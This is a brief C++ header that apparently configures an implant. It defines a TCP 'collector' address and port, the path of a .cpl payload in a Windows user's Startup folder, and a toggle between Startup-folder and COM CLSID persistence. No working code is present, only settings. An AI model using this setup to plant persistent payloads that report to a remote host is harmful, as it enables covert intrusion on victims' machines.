#pragma once

#include <string>

// --- Collector (TCP) ---
inline const char* kRemoteIP = "10.7.32.20";
inline const int kRemotePort = 9000;

// --- Monitored payload ---
inline const wchar_t* kPayloadPath =
    L"C:\\Users\\abdul\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\tomcor.cpl";

// --- Persistence: set kUseStartup true for Startup folder, false for COM CLSID ---
inline const bool kUseStartup = true;

inline const wchar_t* kStartupFolder =
    L"C:\\Users\\abdul\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup";

inline const wchar_t* kComClsid = L"{12345678-1234-1234-1234-1234567890AB}";